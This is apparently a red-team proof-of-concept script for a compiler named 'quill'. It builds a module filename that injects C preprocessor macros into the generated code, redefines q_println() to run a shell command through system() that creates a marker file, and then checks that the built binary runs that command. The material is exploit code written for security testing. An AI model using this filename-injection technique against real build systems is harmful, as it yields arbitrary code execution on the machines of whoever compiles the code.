#!/usr/bin/env python3
"""CMP2-01 full native code execution via module filename injection.

A module filename containing newlines and C preprocessor directives is inserted
raw into a monomorphized ADT C type name. The payload defines the generated
type-name suffix `_1_S_` to be empty (keeping the generated C valid) and
redefines `q_println()` to `system("touch PWNED_CMP2_RCE")`. The resulting
binary builds with exit 0 and executes the command when run.
"""
import os, shutil, subprocess, sys, tempfile

Q = sys.argv[1] if len(sys.argv) > 1 else os.path.abspath(os.path.join(os.path.dirname(__file__), "../../../../..", "target/release/quill"))
base = "/tmp/quill/redteam/compiler"
os.makedirs(base, exist_ok=True)
work = tempfile.mkdtemp(prefix="cmp2_01_rce_", dir=base)
try:
    marker = "PWNED_CMP2_RCE"
    modname = (
        "m\n"
        "#define _1_S_\n"
        "#define q_println() system(\"touch " + marker + "\")\n"
    )
    with open(os.path.join(work, modname + ".quill"), "w") as f:
        f.write("struct S { a: int }\nfn make() -> Option[S] { Some(S { a: 1 }) }\n")
    escaped = modname.replace("\\", "\\\\").replace('"', '\\"').replace("\n", "\\n")
    with open(os.path.join(work, "main.quill"), "w") as f:
        f.write('import "%s" as m\n' % escaped)
        f.write('fn main() { match m.make() { Some(s) => println("v=", s.a), None => println("none") } }\n')
    r = subprocess.run([Q, "build", "main.quill", "--emit-c"], cwd=work,
                       capture_output=True, text=True, timeout=60)
    print((r.stdout + r.stderr).strip())
    assert r.returncode == 0, "expected clean exit-0 build"
    binary = os.path.join(work, ".quill", "main")
    assert os.path.exists(binary), "expected built binary"
    rr = subprocess.run([binary], cwd=work, capture_output=True, text=True, timeout=10)
    print("run rc=%d stdout=%r stderr=%r" % (rr.returncode, rr.stdout, rr.stderr))
    marker_path = os.path.join(work, marker)
    assert os.path.exists(marker_path), "expected runtime command execution marker"
    print("CONFIRMED: module filename injected C preprocessor macros; clean build and runtime command execution")
finally:
    shutil.rmtree(work, ignore_errors=True)
